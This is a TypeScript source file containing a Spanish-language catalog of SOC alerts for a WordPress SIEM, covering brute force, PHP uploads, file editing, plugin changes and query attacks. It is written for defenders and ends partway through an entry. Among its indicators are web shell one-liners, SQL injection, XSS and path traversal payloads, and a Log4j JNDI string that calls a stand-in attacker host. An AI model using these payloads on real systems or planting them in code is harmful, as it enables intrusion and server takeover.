// SOC Alert Catalog - Complete technical documentation for security analysts
export type Severity = 'critical' | 'high' | 'medium' | 'low' | 'info';

export interface MitreTechnique {
  id: string;
  name: string;
  url: string;
}

export interface IOC {
  type: 'log_pattern' | 'file_pattern' | 'behavior' | 'network' | 'user_agent';
  pattern: string;
  description: string;
}

export interface SOCAlert {
  id: string;
  name: string;
  file: string;
  mitre: MitreTechnique[];
  category: string;
  severityLevels: {
    [key in Severity]?: string;
  };
  maliciousReasons: string[];
  triggerConditions: string[];
  technicalIndicators: IOC[];
  falsePositives: string[];
  investigationSteps: string[];
  mitigations: {
    immediate: string[];
    preventive: string[];
  };
  retentionRecommended: string;
  references: {
    name: string;
    url: string;
  }[];
}

import i18n from '@/i18n';
import { SOC_ALERT_CATALOG_EN, SEVERITY_LABELS_EN } from './socAlertCatalog.en';

const SOC_ALERT_CATALOG_ES: Record<string, SOCAlert> = {
  'brute_force': {
    id: 'brute_force',
    name: 'Brute Force Attack Detection',
    file: 'class-brute-force-alert.php',
    mitre: [
      { id: 'T1110', name: 'Brute Force', url: 'https://attack.mitre.org/techniques/T1110/' }
    ],
    category: 'Credential Access / Initial Access',
    severityLevels: {
      low: '3-5 intentos: Actividad sospechosa inicial',
      medium: '6-20 intentos: Ataque activo moderado',
      high: '21-40 intentos: Ataque persistente significativo',
      critical: '41+ intentos o login exitoso tras fuerza bruta: Compromiso potencial'
    },
    maliciousReasons: [
      'Acceso no autorizado a cuentas administrativas',
      'Compromiso total del sitio WordPress',
      'Robo de datos sensibles',
      'Uso del sitio para ataques posteriores',
      'CRÍTICO: Login exitoso después de múltiples intentos fallidos indica posible breach'
    ],
    triggerConditions: [
      'Umbral inicial: 3 intentos fallidos desde la misma IP',
      'Ventana de agregación: 60 segundos para consolidar intentos',
      'Cooldown: 5 minutos después de cada alerta',
      'Disparo inmediato CRÍTICO: Login exitoso después de intentos fallidos',
      'Análisis de patrones: targeted_single_user, targeted_multiple_users, dictionary_attack'
    ],
    technicalIndicators: [
      { type: 'log_pattern', pattern: 'POST /wp-login.php HTTP', description: 'Requests masivos a login' },
      { type: 'behavior', pattern: 'Multiple 401/403 responses', description: 'Respuestas de acceso denegado' },
      { type: 'behavior', pattern: 'Rapid sequential requests (>2/sec)', description: 'Requests automatizados' },
      { type: 'file_pattern', pattern: 'wp_options -> failed_login_attempts', description: 'Tabla de intentos fallidos' }
    ],
    falsePositives: [
      'Usuarios olvidando contraseñas (típicamente <3 intentos)',
      'Gestores de contraseñas mal configurados',
      'Plugins de autenticación con reintentos automáticos',
      'Monitoring tools/uptime checkers mal configurados'
    ],
    investigationSteps: [
      'Verificar origen de IP: whois [IP] && geoiplookup [IP]',
      'Analizar patrones temporales: ¿horario laboral? ¿frecuencia humana vs bot?',
      'Revisar usuarios objetivo: ¿solo admin? ¿usuarios existentes vs aleatorios?',
      'Verificar actividad post-login si hubo éxito: cambios usuarios/permisos, nuevos plugins, modificaciones archivos'
    ],
    mitigations: {
      immediate: [
        'Bloquear IP atacante en firewall/WAF',
        'Forzar cambio de contraseña si hubo login exitoso',
        'Revisar y revocar sesiones activas del usuario comprometido',
        'Activar 2FA inmediatamente'
      ],
      preventive: [
        'Implementar plugin de límite de intentos (Wordfence, Limit Login Attempts)',
        'Cambiar URL de wp-admin (WPS Hide Login)',
        'Implementar CAPTCHA en formularios de login',
        'Configurar fail2ban con jail para WordPress'
      ]
    },
    retentionRecommended: 'Logs: 90 días mínimo. Alertas críticas (breach): 1 año. Evidencia forense: Indefinido',
    references: [
      { name: 'MITRE ATT&CK T1110', url: 'https://attack.mitre.org/techniques/T1110/' },
      { name: 'OWASP Blocking Brute Force', url: 'https://owasp.org/www-community/controls/Blocking_Brute_Force_Attacks' },
      { name: 'WordPress Security Guide', url: 'https://wordpress.org/support/article/brute-force-attacks/' }
    ]
  },

  'php_upload': {
    id: 'php_upload',
    name: 'PHP File Upload Detection',
    file: 'class-php-upload-alert.php',
    mitre: [
      { id: 'T1505.003', name: 'Server Software Component: Web Shell', url: 'https://attack.mitre.org/techniques/T1505/003/' }
    ],
    category: 'Persistence / Defense Evasion',
    severityLevels: {
      critical: 'Cualquier archivo PHP en directorio uploads es crítico'
    },
    maliciousReasons: [
      'Web shells: Permiten ejecución remota de comandos',
      'Backdoors: Acceso persistente al servidor',
      'Cryptominers: Uso no autorizado de recursos',
      'Spam mailers: Conversión en servidor de spam',
      'Data exfiltration: Robo de información sensible',
      'El directorio uploads NO debería contener código ejecutable'
    ],
    triggerConditions: [
      'Disparo inmediato al detectar extensiones sospechosas: .php, .php3, .php4, .php5, .phtml, .phar',
      'Scripts: .asp, .aspx, .jsp, .cgi, .pl, .py, .rb',
      'Ejecutables: .exe, .dll, .bat, .sh, .ps1',
      'Análisis de contenido: Busca indicadores PHP (<?php, <?=)',
      'Deduplicación: 30 segundos de ventana'
    ],
    technicalIndicators: [
      { type: 'file_pattern', pattern: 'ev\u0061l($_P\u004fST[\'cmd\']);', description: 'Ejecución de código remoto' },
      { type: 'file_pattern', pattern: 'syst\u0065m($_G\u0045T[\'command\']);', description: 'Comandos del sistema' },
      { type: 'file_pattern', pattern: 'base64_dec\u006fde(', description: 'Código ofuscado' },
      { type: 'file_pattern', pattern: 'file_get_contents(\'php://input\')', description: 'Input directo PHP' },
      { type: 'file_pattern', pattern: 'c99.php, r57.php, wso.php', description: 'Webshells conocidos' }
    ],
    falsePositives: [
      'Plugins legítimos mal diseñados que suben PHP',
      'Desarrolladores subiendo código de prueba (mala práctica)',
      'Herramientas de migración/backup (deberían usar temp)',
      'NOTA: Incluso los "falsos positivos" son problemas de seguridad'
    ],
    investigationSteps: [
      'NO ejecutar, solo examinar: strings /path/to/file.php | grep -E \'ev\u0061l|exec|system|base64\'',
      'Calcular hash: md5sum y sha256sum del archivo',
      'Verificar origen: timestamp vs logs de acceso, usuario/IP que realizó upload',
      'Buscar más shells: find wp-content/uploads -name "*.php" -type f',
      'Verificar ejecución: revisar access logs buscando requests al archivo'
    ],
    mitigations: {
      immediate: [
        'AISLAR el archivo (no eliminar - evidencia)',
        'Mover a directorio de cuarentena fuera del webroot',
        'Bloquear acceso web al archivo vía .htaccess',
        'Escanear todo el sitio con herramientas anti-malware',
        'Cambiar TODAS las contraseñas'
      ],
      preventive: [
        '.htaccess en wp-content/uploads: <FilesMatch "\\.(?:php|phtml)$"> Deny from all',
        'Configurar políticas de upload restrictivas',
        'Implementar validación de archivos del lado servidor',
        'Usar mod_security con reglas para webshells',
        'Permisos restrictivos (uploads: 755 dirs, 644 files)'
      ]
    },
    retentionRecommended: 'Archivo malicioso: Preservar para análisis forense. Logs: 1 año mínimo. Metadata: Indefinido si compromiso',
    references: [
      { name: 'MITRE ATT&CK T1505.003', url: 'https://attack.mitre.org/techniques/T1505/003/' },
      { name: 'OWASP Unrestricted File Upload', url: 'https://owasp.org/www-community/vulnerabilities/Unrestricted_File_Upload' },
      { name: 'Web Shells Database', url: 'https://github.com/tennc/webshell' }
    ]
  },

  'user_management': {
    id: 'user_management',
    name: 'User Account Management',
    file: 'class-admin-created-alert.php',
    mitre: [
      { id: 'T1136', name: 'Create Account', url: 'https://attack.mitre.org/techniques/T1136/' },
      { id: 'T1098', name: 'Account Manipulation', url: 'https://attack.mitre.org/techniques/T1098/' }
    ],
    category: 'Persistence / Privilege Escalation',
    severityLevels: {
      info: 'Creación/eliminación de usuarios normales',
      high: 'Elevación/degradación de privilegios, creación de administrador'
    },
    maliciousReasons: [
      'Creación no autorizada de admins: Backdoor para acceso persistente',
      'Elevación de privilegios: Movimiento lateral/escalación',
      'Eliminación masiva: Posible cover-up o sabotaje',
      'Cambios de rol sospechosos: Indicador de compromiso',
      'Atacantes crean usuarios "legítimos" para mantener acceso'
    ],
    triggerConditions: [
      'Creación de usuario: Cualquier nuevo usuario (Info)',
      'Creación de admin: Nuevo usuario con rol administrator (High)',
      'Eliminación de usuario: Cualquier eliminación',
      'Cambio de rol: Elevación o degradación de privilegios',
      'Análisis de peso: Administrator(10), Editor(7), Author(5), Contributor(3), Subscriber(1)'
    ],
    technicalIndicators: [
      { type: 'log_pattern', pattern: 'SELECT * FROM wp_users WHERE user_registered > DATE_SUB(NOW(), INTERVAL 1 DAY)', description: 'Usuarios creados recientemente' },
      { type: 'log_pattern', pattern: 'wp_capabilities LIKE \'%administrator%\'', description: 'Búsqueda de administradores' },
      { type: 'behavior', pattern: 'admin2, admin1, wpengine, wpupdate, support, backup', description: 'Nombres de usuario sospechosos' },
      { type: 'behavior', pattern: '@temp-mail, @guerrillamail', description: 'Emails temporales sospechosos' }
    ],
    falsePositives: [
      'Creación legítima por administradores autorizados',
      'Plugins de membership/e-commerce creando suscriptores',
      'Importación masiva de usuarios',
      'Verificar siempre: Horario, IP, contexto de negocio'
    ],
    investigationSteps: [
      'Verificar legitimidad: ¿usuario creador autorizado? ¿horario normal? ¿IP conocida?',
      'Analizar nuevo usuario: wp user get [user_id] --fields=ID,user_login,user_email,roles',
      'Buscar actividad relacionada: otros usuarios creados, cambios plugins/temas',
      'Auditoría admins: wp user list --role=administrator'
    ],
    mitigations: {
      immediate: [
        'Suspender usuario sospechoso inmediatamente',
        'Auditar todos los usuarios administrativos',
        'Revisar logs de actividad del nuevo usuario',
        'Verificar con equipo si cambio fue autorizado'
      ],
      preventive: [
        'Implementar aprobación dual para admins',
        'Registro detallado de cambios (audit trail)',
        'Notificaciones email para cambios de roles',
        'Política de least privilege',
        'Revisión periódica de usuarios y permisos'
      ]
    },
    retentionRecommended: 'Logs cambios usuarios: 1 año. Elevación privilegios: 2 años. Cuentas backdoor: Indefinido',
    references: [
      { name: 'MITRE ATT&CK T1136', url: 'https://attack.mitre.org/techniques/T1136/' },
      { name: 'MITRE ATT&CK T1098', url: 'https://attack.mitre.org/techniques/T1098/' },
      { name: 'CIS Controls Account Management', url: 'https://www.cisecurity.org/controls' }
    ]
  },

  'file_editor': {
    id: 'file_editor',
    name: 'File Editor Access/Modification',
    file: 'class-file-editor-alert.php',
    mitre: [
      { id: 'T1059', name: 'Command and Scripting Interpreter', url: 'https://attack.mitre.org/techniques/T1059/' }
    ],
    category: 'Execution / Defense Evasion',
    severityLevels: {
      low: 'Acceso al editor (cooldown 15 min)',
      medium: 'Modificación de archivos CSS/JS (posible defacement)',
      critical: 'Modificación de archivos PHP (posible RCE)'
    },
    maliciousReasons: [
      'Editor de temas/plugins = RCE instantáneo en archivos PHP',
      'Permite inyección de backdoors sin subir archivos',
      'Modificación de core files para persistencia',
      'Defacement mediante CSS/JS',
      'No hay razón legítima para editar código en producción',
      'Anti-pattern de seguridad: El editor debería estar deshabilitado'
    ],
    triggerConditions: [
      'Acceso al editor: theme-editor.php o plugin-editor.php (Low, cooldown 15min)',
      'Modificación detectada: POST con newcontent (severidad según extensión)',
      'Análisis de contenido PHP: ev\u0061l(), syst\u0065m(), exec(), base64_dec\u006fde()',
      'Funciones peligrosas: file_get_contents(), include(), require()',
      'Accesos sospechosos: $_P\u004fST, $_G\u0045T, $_R\u0045QUEST'
    ],
    technicalIndicators: [
      { type: 'file_pattern', pattern: 'ev\u0061l(base64_dec\u006fde($_P\u004fST[\'cmd\']));', description: 'Código malicioso ultra-sospechoso' },
      { type: 'file_pattern', pattern: '@ass\u0065rt($_R\u0045QUEST[\'code\']);', description: 'Ejecución de código remoto' },
      { type: 'file_pattern', pattern: 'create_function(\'\', $_G\u0045T[\'func\']);', description: 'Función dinámica maliciosa' },
      { type: 'file_pattern', pattern: 'add_action(\'init\', \'malicious_function\');', description: 'Hook comprometido' },
      { type: 'behavior', pattern: 'theme-editor.php, plugin-editor.php access', description: 'Acceso al editor de archivos' }
    ],
    falsePositives: [
      'Desarrolladores sin conocimiento de mejores prácticas',
      'Troubleshooting de emergencia (aún así, mala práctica)',
      'Personalización de temas por diseñadores',
      'IMPORTANTE: Incluso uso "legítimo" es un riesgo de seguridad'
    ],
    investigationSteps: [
      'Verificar usuario editor: historial acciones usuario en logs',
      'Analizar modificaciones: comparar con backup/versión original',
      'Buscar código ofuscado/encoded y funciones peligrosas',
      'Timeline eventos: ¿edición fuera horario? ¿IP desconocida? ¿múltiples archivos?'
    ],
    mitigations: {
      immediate: [
        'Revertir cambios sospechosos',
        'Comparar con versiones limpias de themes/plugins',
        'Escanear en busca de malware',
        'Auditar todos los archivos modificados recientemente'
      ],
      preventive: [
        'wp-config.php: define(\'DISALLOW_FILE_EDIT\', true);',
        'define(\'DISALLOW_FILE_MODS\', true);',
        'Usar control de versiones (Git)',
        'Desarrollo local + deployment controlado',
        'File integrity monitoring'
      ]
    },
    retentionRecommended: 'Logs acceso editor: 6 meses. Modificaciones: 1 año. Código malicioso: Indefinido',
    references: [
      { name: 'WordPress Hardening', url: 'https://wordpress.org/support/article/hardening-wordpress/' },
      { name: 'OWASP Code Injection', url: 'https://owasp.org/www-community/attacks/Code_Injection' }
    ]
  },

  'plugin_changes': {
    id: 'plugin_changes',
    name: 'Plugin Change Detection',
    file: 'class-plugin-change-alert.php',
    mitre: [
      { id: 'T1072', name: 'Software Deployment Tools', url: 'https://attack.mitre.org/techniques/T1072/' },
      { id: 'T1505', name: 'Server Software Component', url: 'https://attack.mitre.org/techniques/T1505/' }
    ],
    category: 'Persistence / Defense Evasion',
    severityLevels: {
      info: 'Instalación de plugin, actualización de plugin',
      low: 'Desactivación de plugin',
      medium: 'Activación de plugin',
      high: 'Eliminación de plugin'
    },
    maliciousReasons: [
      'Plugins maliciosos: Principal vector de ataque en WordPress',
      'Supply chain attacks: Plugins comprometidos en repositorio',
      'Backdoors disfrazados: Plugins con nombres legítimos pero código malicioso',
      'Privilege escalation: Plugins vulnerables para escalar privilegios',
      'Data harvesting: Plugins que roban información'
    ],
    triggerConditions: [
      'Activación: Hook activated_plugin',
      'Desactivación: Hook deactivated_plugin',
      'Instalación: Hook upgrader_process_complete con action=install',
      'Actualización: Hook upgrader_process_complete con action=update',
      'Eliminación: Hook deleted_plugin'
    ],
    technicalIndicators: [
      { type: 'file_pattern', pattern: 'wp-striplple, wp-vcd, initiatior', description: 'Plugins maliciosos conocidos' },
      { type: 'file_pattern', pattern: 'ev\u0061l-php, wp-filemanager', description: 'Plugins peligrosos' },
      { type: 'behavior', pattern: '*backup*, *clone*, *migrate*', description: 'Nombres genéricos sospechosos' },
      { type: 'behavior', pattern: 'Plugins fuera de wp-content/plugins', description: 'Ubicaciones anómalas' },
      { type: 'behavior', pattern: 'Plugins con permisos 777', description: 'Permisos inseguros' }
    ],
    falsePositives: [
      'Actualizaciones automáticas programadas',
      'Instalaciones legítimas por administradores',
      'Plugins de desarrollo/staging',
      'Mantenimiento planificado'
    ],
    investigationSteps: [
      'Verificar origen: wp plugin verify [plugin-name]',
      'Comparar con repositorio: wp plugin check-update [plugin-name]',
      'Buscar código sospechoso: grep -r "ev\u0061l\\|base64\\|exec" wp-content/plugins/[plugin-name]',
      'Verificar reputación: ¿repositorio oficial? ¿instalaciones activas? ¿reviews?'
    ],
    mitigations: {
      immediate: [
        'Desactivar plugins sospechosos',
        'Verificar integridad con checksums oficiales',
        'Escanear con WPScan o similar',
        'Revisar cambios no autorizados'
      ],
      preventive: [
        'Política de aprobación para nuevos plugins',
        'Solo plugins del repositorio oficial',
        'Actualizaciones en staging primero',
        'Monitoreo de vulnerabilidades (WPVulnDB)',
        'Restricción de capacidad install_plugins'
      ]
    },
    retentionRecommended: 'Registros cambios: 1 año. Plugins eliminados sospechosos: Backup análisis. Logs instalación: 6 meses',
    references: [
      { name: 'WordPress Plugin Security', url: 'https://developer.wordpress.org/plugins/wordpress-org/plugin-security/' },
      { name: 'WPScan Vulnerability Database', url: 'https://wpscan.com' }
    ]
  },

  'theme_changes': {
    id: 'theme_changes',
    name: 'Theme Change Detection',
    file: 'class-theme-change-alert.php',
    mitre: [
      { id: 'T1505', name: 'Server Software Component', url: 'https://attack.mitre.org/techniques/T1505/' }
    ],
    category: 'Defense Evasion / Impact',
    severityLevels: {
      low: 'Desactivación de tema',
      medium: 'Activación de tema, eliminación de tema',
      high: 'Instalación de tema nuevo'
    },
    maliciousReasons: [
      'Temas nulled/pirata: Contienen backdoors y malware',
      'Theme switching: Puede romper funcionalidad/seguridad',
      'Código malicioso en functions.php: Ejecución automática',
      'Defacement: Cambio visual completo del sitio',
      'Data leakage: Temas que exponen información sensible'
    ],
    triggerConditions: [
      'Cambio de tema: Hook switch_theme',
      'Instalación: Hook upgrader_process_complete type=theme',
      'Actualización: Hook upgrader_process_complete action=update',
      'Eliminación: Hook deleted_theme',
      'Parent theme check: Detecta cambios en child themes'
    ],
    technicalIndicators: [
      { type: 'file_pattern', pattern: '@ini_set(\'display_errors\', 0);', description: 'Código de tema nulled' },
      { type: 'file_pattern', pattern: '$GLOBALS[\'_876\'] = base64_dec\u006fde', description: 'Código ofuscado malicioso' },
      { type: 'network', pattern: 'wp_remote_get(\'http://suspicious.example\')', description: 'Comunicación externa' },
      { type: 'file_pattern', pattern: 'theme_temp_setup function hook', description: 'Hook sospechoso en functions.php' }
    ],
    falsePositives: [
      'Cambios planificados de diseño',
      'Testing de temas en staging',
      'Actualizaciones automáticas de seguridad',
      'Desarrollo de child themes'
    ],
    investigationSteps: [
      'Verificar legitimidad: ¿fuente oficial? ¿versión nulled? ¿licencia válida?',
      'Análisis código: grep -r "http://" wp-content/themes/[theme-name]',
      'Buscar ofuscación: grep -r "base64_dec\u006fde\\|ev\u0061l\\|gzinflate"',
      'Comparar con original: diff con versión oficial, verificar checksums'
    ],
    mitigations: {
      immediate: [
        'Revertir a tema anterior si es sospechoso',
        'Escanear tema con herramientas de seguridad',
        'Verificar integridad de archivos',
        'Backup antes de cualquier cambio'
      ],
      preventive: [
        'Solo temas de fuentes confiables',
        'Evitar temas nulled/pirata',
        'Testing en staging',
        'Monitoreo de cambios en functions.php',
        'Child themes para personalizaciones'
      ]
    },
    retentionRecommended: 'Cambios tema: 1 año. Temas eliminados: Backup 6 meses. Código sospechoso: Indefinido',
    references: [
      { name: 'Theme Security Guidelines', url: 'https://developer.wordpress.org/themes/theme-security/' },
      { name: 'ThemeForest Malicious Code Check', url: 'https://help.author.envato.com/hc/en-us/articles/226892547' }
    ]
  },

  'core_update': {
    id: 'core_update',
    name: 'WordPress Core Update/Downgrade',
    file: 'class-core-update-alert.php',
    mitre: [
      { id: 'T1072', name: 'Software Deployment Tools', url: 'https://attack.mitre.org/techniques/T1072/' }
    ],
    category: 'Defense Evasion',
    severityLevels: {
      info: 'Actualización normal de WordPress',
      high: 'DOWNGRADE de versión (altamente sospechoso)'
    },
    maliciousReasons: [
      'Downgrades: Reintroducen vulnerabilidades parcheadas',
      'Versiones modificadas: Core alterado con backdoors',
      'Actualizaciones falsas: Instalación de WordPress troyanizado',
      'Timing sospechoso: Updates fuera de horario/no autorizados',
      'Los downgrades NUNCA son normales en producción'
    ],
    triggerConditions: [
      'Update manual: Hook _core_updated_successfully',
      'Update automático: Hook automatic_updates_complete',
      'Detección de downgrade: version_compare() detecta versión menor',
      'Análisis versiones: old_version vs new_version'
    ],
    technicalIndicators: [
      { type: 'file_pattern', pattern: 'wp-includes/version.php (alterado)', description: 'Archivo de versión modificado' },
      { type: 'file_pattern', pattern: 'wp-admin/includes/update.php hooks', description: 'Hooks maliciosos en updater' },
      { type: 'behavior', pattern: 'Versiones beta/RC en producción', description: 'Versiones no estables' },
      { type: 'behavior', pattern: 'Versiones muy antiguas (>2 major)', description: 'Downgrade significativo' }
    ],
    falsePositives: [
      'Actualizaciones automáticas legítimas',
      'Rollback planificado por problemas de compatibilidad',
      'Entornos de desarrollo/testing',
      'NOTA: Downgrades en producción siempre requieren investigación'
    ],
    investigationSteps: [
      'Verificar integridad: wp core verify-checksums --skip-plugins --skip-themes',
      'Versión actual: wp core version --extra',
      'Analizar contexto: ¿update autorizado? ¿usuario que ejecutó? ¿método?',
      'Para downgrades: verificar INMEDIATAMENTE razón, buscar archivos modificados'
    ],
    mitigations: {
      immediate: [
        'Para downgrades: Investigación URGENTE',
        'Verificar checksums de todos los archivos core',
        'Comparar con instalación limpia',
        'Buscar modificaciones no autorizadas'
      ],
      preventive: [
        'wp-config.php: define(\'WP_AUTO_UPDATE_CORE\', \'minor\');',
        'Política de actualizaciones documentada',
        'Testing en staging antes de producción',
        'Backups antes de actualizaciones',
        'Monitoreo integridad archivos'
      ]
    },
    retentionRecommended: 'Logs actualizaciones: 2 años. Downgrades: Investigación indefinida. Checksums fallidos: Evidencia permanente',
    references: [
      { name: 'WordPress Update Services', url: 'https://wordpress.org/support/article/update-services/' },
      { name: 'Core Checksums Verification', url: 'https://developer.wordpress.org/cli/commands/core/verify-checksums/' }
    ]
  },

  'suspicious_query': {
    id: 'suspicious_query',
    name: 'Suspicious Query Detection',
    file: 'class-suspicious-query-alert.php',
    mitre: [
      { id: 'T1190', name: 'Exploit Public-Facing Application', url: 'https://attack.mitre.org/techniques/T1190/' }
    ],
    category: 'Initial Access / Execution',
    severityLevels: {
      low: 'Plantillas simples sin resolver: coincidencia ambigua, sin ejecución confirmada',
      medium: 'XSS patterns (2-3 detecciones)',
      high: 'XSS múltiple, Path Traversal, LDAP Injection',
      critical: 'SQL Injection, Code Execution, XXE, Flood Attack (5+ queries en 30s)'
    },
    maliciousReasons: [
      'SQL Injection: patrón asociado a posibles intentos de manipular consultas',
      'Code Execution: patrón compatible con un intento; no confirma ejecución ni compromiso',
      'XSS: Robo de sesiones, defacement, phishing',
      'Path Traversal: Lectura de archivos sensibles',
      'LDAP/XXE: Ataques a servicios internos',
      'Flood attacks: DoS o intentos automatizados de explotación'
    ],
    triggerConditions: [
      'Análisis tiempo real: GET, POST, COOKIE, URI, Headers',
      'Flood detection: 5+ queries maliciosas en 30 segundos',
      'Cooldown: 5 minutos después de flood',
      'Patrones: 200+ regex en 6 categorías',
      'SQL: UNION SELECT, OR 1=1, benchmark(), sleep()'
    ],
    technicalIndicators: [
      { type: 'log_pattern', pattern: '\' OR \'1\'=\'1', description: 'SQL Injection clásico' },
      { type: 'log_pattern', pattern: '"><script>alert(1)</script>', description: 'XSS básico' },
      { type: 'log_pattern', pattern: '../../../../../../etc/passwd', description: 'Path Traversal' },
      { type: 'log_pattern', pattern: '\'; DROP TABLE users--', description: 'SQL Drop malicioso' },
      { type: 'log_pattern', pattern: '${jndi:ldap://attacker.example/a}', description: 'Log4j exploit' }
    ],
    falsePositives: [
      'Rastreadores que solicitan cadenas JavaScript con plantillas simples sin resolver; validar petición y registros',
      'Herramientas de desarrollo legítimas',
      'Plugins de seguridad haciendo tests',
      'Contenido de posts/páginas con código ejemplo',
      'URLs con caracteres especiales legítimos',
      'Flood: Bots de búsqueda mal configurados'
    ],
    investigationSteps: [
      'Extraer requests atacante: grep "IP_ADDRESS" access.log | tail -100',
      'Identificar vectores: grep -E "UNION|SELECT|<script|ev\u0061l" access.log',
      'Verificar éxito: respuestas 200 vs 403/404, tamaño respuestas',
      'Para floods: identificar herramienta (User-Agent), patrón ataque'
    ],
    mitigations: {
      immediate: [
        'Bloquear IP atacante en WAF/firewall',
        'Rate limiting agresivo para IP',
        'Revisar si algún payload tuvo éxito',
        'Auditar cambios recientes en DB/files'
      ],
      preventive: [
        'WAF con reglas OWASP Core Rule Set',
        'Prepared statements en código custom',
        'Input validation/sanitization',
        'Content Security Policy para XSS',
        'Fail2ban con jails específicos'
      ]
    },
    retentionRecommended: 'Queries maliciosas: 6 meses. Flood attacks: 1 año. Ataques exitosos: Indefinido. IPs: Lista negra 90 días',
    references: [
      { name: 'OWASP Top 10 A03:2021', url: 'https://owasp.org/Top10/A03_2021-Injection/' },
      { name: 'ModSecurity CRS', url: 'https://coreruleset.org/' },
      { name: 'SQLMap Detection Guide', url: 'https://www.trustwave.com/en-us/resources/blogs/spiderlabs-blog/detecting-sqlmap/' }
    ]
  },

  'scanner_detection': {
    id: 'scanner_detection',
    name: 'Security Scanner Detection',
    file: 'class-scanner-detection-alert.php',
    mitre: [
      { id: 'T1595', name: 'Active Scanning', url: 'https://attack.mitre.org/techniques/T1595/' },
      { id: 'T1046', name: 'Network Service Scanning', url: 'https://attack.mitre.org/techniques/T1046/' }
    ],
    category: 'Reconnaissance',
    severityLevels: {
      low: 'Herramientas de información (WhatWeb, curl, wget)',
      medium: 'Directory bruteforcers (Gobuster, DirBuster), WAF detectors',
      high: 'Vulnerability scanners (Nikto, WPScan, Nessus, Acunetix)',
      critical: 'SQL injection tools (SQLMap), exploitation frameworks (Metasploit)'
    },
    maliciousReasons: [
      'Reconnaissance: Primera fase de un ataque dirigido',
      'Vulnerability discovery: Búsqueda automatizada de puntos débiles',
      'Attack preparation: Mapeo antes de explotación',
      'Automated exploitation: Herramientas que explotan automáticamente',
      'Scanner + vulnerabilidad encontrada = compromiso inminente'
    ],
    triggerConditions: [
      'User-Agent matching: 50+ patterns de herramientas conocidas',
      'Behavioral analysis: Patrones de scanning (404s rápidos, paths conocidos)',
      'Context enhancement: Severity aumenta si hay login attempts o 404s',
      'Cooldown: 5 minutos por IP/tool',
      'Critical response: Para Metasploit, SQLMap, Commix'
    ],
    technicalIndicators: [
      { type: 'user_agent', pattern: 'sqlmap/1.5.2#stable', description: 'SQLMap tool' },
      { type: 'user_agent', pattern: 'Mozilla/5.0 (compatible; Nmap Scripting Engine)', description: 'Nmap scanner' },
      { type: 'user_agent', pattern: 'WPScan v3.8.22', description: 'WordPress scanner' },
      { type: 'user_agent', pattern: 'Nikto/2.1.5', description: 'Nikto web scanner' },
      { type: 'behavior', pattern: 'Múltiples 404 en <1 segundo', description: 'Comportamiento de scanner' }
    ],
    falsePositives: [
      'SEO crawlers legítimos',
      'Herramientas de monitoreo/uptime',
      'Servicios de seguridad contratados',
      'Developers usando curl/wget',
      'Verificar siempre: IP origen, frecuencia, contexto'
    ],
    investigationSteps: [
      'User-Agent analysis: grep -i "scanner\\|nikto\\|sqlmap\\|wpscan" access.log',
      'Paths intentados: awk \'$9 == 404 {print $7}\' access.log | sort | uniq -c',
      'Evaluar alcance: duración scan, número requests, paths probados',
      'Para críticos (SQLMap/Metasploit): asumir intento explotación activa'
    ],
    mitigations: {
      immediate: [
        'Bloquear IP por User-Agent + comportamiento',
        'Rate limiting agresivo',
        'Para herramientas críticas: Investigación urgente',
        'Honey pots para detectar scanning'
      ],
      preventive: [
        'Nginx: if ($http_user_agent ~* (nikto|sqlmap|wpscan)) { return 403; }',
        'Implementar tarpit/slowdown para scanners',
        'Fake responses para paths comunes (/admin -> 200 OK fake)',
        'CloudFlare/WAF con reglas anti-scanner',
        'Fail2ban con jail para scanners'
      ]
    },
    retentionRecommended: 'Scanner detections: 6 meses. Critical tools: 1 año. Scanning campaigns: Análisis indefinido',
    references: [
      { name: 'MITRE ATT&CK T1595', url: 'https://attack.mitre.org/techniques/T1595/' },
      { name: 'SANS Detecting Scanners', url: 'https://www.sans.org/white-papers/36962/' },
      { name: 'SecLists User-Agents', url: 'https://github.com/danielmiessler/SecLists/tree/master/Fuzzing/User-Agents' }
    ]
  },

  'system.auto_update_plugin': {
    id: 'system.auto_update_plugin',
    name: 'Plugin Auto-Update Detection',
    file: 'siem-wordpress.php',
    mitre: [],
    category: 'System / Maintenance',
    severityLevels: {
      info: 'Plugin actualizado automáticamente con éxito'
    },
    maliciousReasons: [
      'Supply chain: actualizaciones legítimas pueden contener código comprometido',
      'Incompatibilidades post-actualización pueden exponer vulnerabilidades'
    ],
    triggerConditions: [
      'WordPress auto-update ejecuta upgrader_process_complete para plugins',
      'SIEM WordPress detecta el hook y envía evento canónico al SIEM'
    ],
    technicalIndicators: [],
    falsePositives: [
      'Todas las actualizaciones automáticas legítimas son comportamiento esperado'
    ],
    investigationSteps: [
      'Verificar versión instalada vs versión oficial del repositorio',
      'Revisar changelog para cambios de seguridad',
      'Confirmar funcionalidad del sitio post-actualización',
      'Comparar hash de archivos con la versión oficial'
    ],
    mitigations: {
      immediate: [
        'Revertir plugin si causa problemas',
        'Desactivar plugin temporalmente si hay incompatibilidades'
      ],
      preventive: [
        'Mantener backups regulares',
        'Probar actualizaciones en staging primero',
        'Monitorizar changelogs de plugins críticos'
      ]
    },
    retentionRecommended: '90 días',
    references: [
      { name: 'WordPress Auto Updates API', url: 'https://developer.wordpress.org/reference/hooks/auto_update_plugin/' }
    ]
  },

  'system.auto_update_theme': {
    id: 'system.auto_update_theme',
    name: 'Theme Auto-Update Detection',
    file: 'siem-wordpress.php',
    mitre: [],
    category: 'System / Maintenance',
    severityLevels: {
      info: 'Tema actualizado automáticamente con éxito'
    },
    maliciousReasons: [
      'Supply chain attacks vía temas comprometidos',
      'Pérdida de customizaciones en temas sin child theme'
    ],
    triggerConditions: [
      'WordPress auto-update ejecuta upgrader_process_complete para temas',
      'SIEM WordPress detecta el hook y envía evento canónico al SIEM'
    ],
    technicalIndicators: [],
    falsePositives: [
      'Todas las actualizaciones automáticas legítimas son comportamiento esperado'
    ],
    investigationSteps: [
      'Verificar integridad visual del sitio',
      'Confirmar que child themes no se vieron afectados',
      'Revisar changelog del tema actualizado'
    ],
    mitigations: {
      immediate: [
        'Revertir tema si el diseño se ve afectado',
        'Restaurar backup si se perdieron customizaciones'
      ],
      preventive: [
        'Usar child themes para todas las customizaciones',
        'Backups automáticos pre-actualización',
        'Testing en staging antes de producción'
      ]
    },
    retentionRecommended: '90 días',
    references: [
      { name: 'WordPress Auto Updates API', url: 'https://developer.wordpress.org/reference/hooks/auto_update_theme/' }
    ]
  },

  'system.auto_update_state_changed': {
    id: 'system.auto_update_state_changed',
    name: 'Auto-Update State Changed',
    file: 'siem-wordpress.php',
    mitre: [
      { id: 'T1562.001', name: 'Impair Defenses: Disable or Modify Tools', url: 'https://attack.mitre.org/techniques/T1562/001/' }
    ],
